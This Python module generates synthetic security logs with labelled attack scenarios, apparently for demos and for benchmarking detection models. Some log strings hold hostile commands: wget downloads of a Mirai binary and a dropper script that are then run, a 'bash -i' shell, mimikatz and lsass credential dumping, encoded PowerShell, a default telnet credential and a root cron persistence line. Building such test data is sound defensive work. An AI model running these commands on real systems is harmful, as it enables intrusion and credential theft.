"""Synthetic multi-source dataset (Windows, Linux server, Android, IoT, cloud) with embedded attack scenarios.

Used to seed a fresh installation for demos and as labelled data for model benchmarking.
"""

import random
from datetime import datetime, timedelta
from typing import Any

from .utils import iso, utcnow

WIN_HOSTS = [f"WIN-WS-{i:02d}" for i in range(1, 11)] + ["WIN-DC-01"]
SERVERS = ["SRV-WEB-01", "SRV-DB-01", "SRV-APP-02"]
PHONES = ["PIXEL-7-01", "PIXEL-7-02", "PIXEL-7-03", "GALAXY-S23-01"]
IOT = ["CAM-01", "CAM-02", "CAM-04", "THERM-01", "ROUTER-01"]
CLOUD = ["aws-prod", "azure-tenant"]
USERS = ["alice", "bob", "carol", "dave", "erin", "frank", "svc_backup"]
APPS = ["com.whatsapp", "com.google.android.gm", "com.slack", "com.instagram.android"]


def _ip(rng: random.Random) -> str:
    return f"10.0.{rng.randint(1, 4)}.{rng.randint(10, 250)}"


def _ts(rng: random.Random, start: datetime, days: int) -> datetime:
    day = rng.randrange(days)
    hour = rng.choice(range(7, 20)) if rng.random() < 0.9 else rng.randrange(24)
    return start + timedelta(days=day, hours=hour, minutes=rng.randrange(60), seconds=rng.randrange(60))


def _rec(ts: datetime, source: str, severity: str, event_type: str, message: str, device: str,
         user: str | None = None, ip: str | None = None, **meta: Any) -> dict[str, Any]:
    return {"timestamp": iso(ts), "source": source, "severity": severity, "event_type": event_type,
            "message": message, "device_id": device, "user": user, "ip_address": ip, "metadata": meta}


def _win(ts: datetime, event_id: int, host: str, user: str, ip: str | None = None, **data: Any) -> dict[str, Any]:
    event_data = {"TargetUserName": user, "IpAddress": ip or "-", **data}
    return {"@timestamp": iso(ts), "winlog": {"event_id": event_id, "computer_name": host, "channel": "Security",
                                              "provider_name": "Microsoft-Windows-Security-Auditing",
                                              "event_data": event_data}}


def normal_record(rng: random.Random, ts: datetime) -> dict[str, Any]:
    kind = rng.choices(["windows", "server", "android", "iot", "cloud"], weights=[35, 20, 15, 18, 12])[0]
    user = rng.choice(USERS[:6])
    if kind == "windows":
        host = rng.choice(WIN_HOSTS)
        roll = rng.random()
        if roll < 0.45:
            return _win(ts, 4624, host, user, _ip(rng), LogonType="2")
        if roll < 0.7:
            return _win(ts, 4634, host, user)
        if roll < 0.9:
            proc = rng.choice(["chrome.exe", "outlook.exe", "teams.exe", "excel.exe", "explorer.exe"])
            return _win(ts, 4688, host, user, NewProcessName=f"C:/Program Files/{proc}".replace("/", chr(92)))
        if roll < 0.96:
            return _win(ts, 4625, host, user, _ip(rng), LogonType="2")
        return _rec(ts, "windows", "info", "network", f"Outbound connection to {_ip(rng)}:443", host, user,
                    _ip(rng), dest_port=443, bytes_out=rng.randint(500, 90_000))
    if kind == "server":
        host = rng.choice(SERVERS)
        return rng.choice([
            _rec(ts, "server", "info", "auth_success", f"Accepted publickey for deploy from {_ip(rng)} port "
                 f"{rng.randint(40000, 60000)} ssh2", host, "deploy", _ip(rng)),
            _rec(ts, "server", "info", "http_request", f"GET /api/orders HTTP/1.1 200 {rng.randint(200, 9000)}",
                 host, None, _ip(rng), status=200, method="GET"),
            _rec(ts, "server", "info", "cron", "CRON[2211]: (root) CMD (/usr/local/bin/backup.sh) completed",
                 host, "root"),
        ])
    if kind == "android":
        dev = rng.choice(PHONES)
        app = rng.choice(APPS)
        return rng.choice([
            _rec(ts, "android", "info", "app_start", f"ActivityManager: Start proc {app}", dev, user, app=app),
            _rec(ts, "android", "info", "network", f"Wi-Fi connected to CorpNet, ip {_ip(rng)}", dev, user,
                 _ip(rng)),
        ])
    if kind == "iot":
        dev = rng.choice(IOT)
        return _rec(ts, "iot", "info", "telemetry", f"MQTT publish sensors/{dev.lower()}/status heartbeat ok "
                    f"temp={rng.uniform(18, 27):.1f}", dev, None, _ip(rng), topic=f"sensors/{dev.lower()}/status")
    acct = rng.choice(CLOUD)
    return rng.choice([
        _rec(ts, "cloud", "info", "auth_success", f"ConsoleLogin success for {user}", acct, user,
             f"52.{rng.randint(0, 200)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}"),
        _rec(ts, "cloud", "info", "data_transfer", f"GetObject reports/{rng.randint(1, 99)}.csv by svc_reports",
             acct, "svc_reports", _ip(rng), bytes_out=rng.randint(10_000, 2_000_000)),
        _rec(ts, "cloud", "info", "api_call", f"DescribeInstances by {user}", acct, user, _ip(rng)),
    ])


def attack_records(now: datetime) -> list[tuple[dict[str, Any], str]]:
    """Seven multi-stage attack scenarios across all device classes, returned as (record, scenario)."""
    out: list[tuple[dict[str, Any], str]] = []

    def add(scenario: str, rec: dict[str, Any]) -> None:
        out.append((rec, scenario))

    # 1. RDP brute force -> logon -> privilege -> credential dumping -> log clearing on the domain controller
    t = now - timedelta(hours=30)
    attacker = "185.220.101.47"
    for i in range(35):
        add("brute_force", _win(t + timedelta(seconds=20 * i), 4625, "WIN-DC-01", "administrator", attacker,
                                LogonType="10"))
    t += timedelta(minutes=13)
    add("brute_force", _win(t, 4624, "WIN-DC-01", "administrator", attacker, LogonType="10"))
    add("brute_force", _win(t + timedelta(minutes=1), 4672, "WIN-DC-01", "administrator", attacker))
    add("brute_force", _rec(t + timedelta(minutes=4), "windows", "critical", "credential_dumping",
                            "procdump.exe -ma lsass.exe lsass.dmp; mimikatz sekurlsa::logonpasswords executed",
                            "WIN-DC-01", "administrator", attacker, process="mimikatz.exe"))
    add("brute_force", _win(t + timedelta(minutes=9), 1102, "WIN-DC-01", "administrator", attacker))

    # 2. Ransomware on a workstation launched by encoded PowerShell
    t = now - timedelta(hours=9)
    add("ransomware", _win(t, 4688, "WIN-WS-07", "dave", NewProcessName="powershell.exe",
                           CommandLine="powershell.exe -nop -w hidden -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAA="))
    add("ransomware", _rec(t + timedelta(minutes=1), "windows", "warning", "network",
                           "Outbound connection to 45.142.212.61:4444", "WIN-WS-07", "dave", "45.142.212.61",
                           dest_port=4444, bytes_out=4_800_000))
    add("ransomware", _win(t + timedelta(minutes=2), 4698, "WIN-WS-07", "dave", TaskName=chr(92) + "WinUpdateSvc"))
    for i in range(4):
        add("ransomware", _rec(t + timedelta(minutes=6 + i), "windows", "critical", "ransomware",
                               f"Files encrypted with .locked extension in C:/Users/dave/Documents ({250 * (i + 1)} "
                               "files) - ransom note README_RESTORE.txt dropped", "WIN-WS-07", "dave"))

    # 3. Android premium-SMS malware
    t = now - timedelta(hours=20)
    add("mobile_sms", _rec(t, "android", "warning", "permission_change",
                           "com.flashlight.pro requested permission android.permission.SEND_SMS", "PIXEL-7-03",
                           "carol", app="com.flashlight.pro"))
    for i in range(5):
        add("mobile_sms", _rec(t + timedelta(minutes=3 + i), "android", "warning", "sms_activity",
                               "premium SMS sent to +1-900-555-0199 by com.flashlight.pro", "PIXEL-7-03", "carol",
                               "102.89.33.14", app="com.flashlight.pro"))

    # 4. IoT camera hijack (Mirai-style)
    t = now - timedelta(hours=14)
    for i in range(3):
        add("iot_botnet", _rec(t + timedelta(minutes=i), "iot", "warning", "iot_remote_access",
                               "telnet login with default credential root/xc3511", "CAM-04", "root",
                               "61.177.172.13", dest_port=23))
    add("iot_botnet", _rec(t + timedelta(minutes=4), "iot", "error", "suspicious_process",
                           "busybox wget http://61.177.172.13/mirai.arm7 -O /tmp/m; chmod +x /tmp/m", "CAM-04",
                           "root", "61.177.172.13", dest_port=2323))
    add("iot_botnet", _rec(t + timedelta(minutes=6), "iot", "warning", "firmware_change",
                           "firmware image modified outside maintenance window", "CAM-04", "root"))

    # 5. Cloud key theft and exfiltration
    t = now - timedelta(hours=5)
    add("cloud_exfil", _rec(t, "cloud", "warning", "iam_change", "CreateAccessKey for svc_backup", "aws-prod",
                            "svc_backup", "103.251.214.20"))
    add("cloud_exfil", _rec(t + timedelta(minutes=2), "cloud", "warning", "iam_change",
                            "AttachUserPolicy AdministratorAccess to svc_backup", "aws-prod", "svc_backup",
                            "103.251.214.20"))
    for i in range(6):
        add("cloud_exfil", _rec(t + timedelta(minutes=5 + i), "cloud", "warning", "data_transfer",
                                f"GetObject customer-db-backup/part-{i}.tar.gz by svc_backup", "aws-prod",
                                "svc_backup", "103.251.214.20", bytes_out=120_000_000 + i * 1_000_000))

    # 6. Reconnaissance against the web server
    t = now - timedelta(hours=40)
    add("recon", _rec(t, "server", "warning", "port_scan", "SYN port scan detected from 91.240.118.172 (1024 ports)",
                      "SRV-WEB-01", None, "91.240.118.172"))
    for i in range(8):
        add("recon", _rec(t + timedelta(minutes=2, seconds=5 * i), "server", "warning", "auth_failure",
                          "POST /wp-login.php HTTP/1.1 401 - authentication failure", "SRV-WEB-01", "admin",
                          "91.240.118.172", status=401))

    # 7. Linux dropper + cron persistence on the database server
    t = now - timedelta(hours=3)
    add("linux_dropper", _rec(t, "server", "error", "suspicious_process",
                              "wget http://5.188.206.14/x.sh -O /tmp/x.sh; chmod +x /tmp/x.sh; bash -i",
                              "SRV-DB-01", "postgres", "5.188.206.14"))
    for i in range(3):
        add("linux_dropper", _rec(t + timedelta(minutes=1 + i), "server", "warning", "privilege_escalation",
                                  "sudo: postgres : COMMAND=/bin/bash - became root", "SRV-DB-01", "postgres"))
    add("linux_dropper", _rec(t + timedelta(minutes=5), "server", "warning", "persistence",
                              "crontab modified for user root: */5 * * * * /tmp/x.sh", "SRV-DB-01", "root"))
    return out


def generate(count: int = 1500, days: int = 7, seed: int = 7) -> list[tuple[dict[str, Any], str | None]]:
    """Return chronologically ordered (record, scenario) tuples; scenario is None for benign events."""
    rng = random.Random(seed)
    now = utcnow().replace(microsecond=0)
    start = now - timedelta(days=days)
    data: list[tuple[dict[str, Any], str | None]] = [(normal_record(rng, _ts(rng, start, days)), None)
                                                     for _ in range(count)]
    data += attack_records(now)
    data = [(r, s) for r, s in data if (r.get("timestamp") or r.get("@timestamp")) <= iso(now)]
    data.sort(key=lambda x: x[0].get("timestamp") or x[0].get("@timestamp"))
    return data
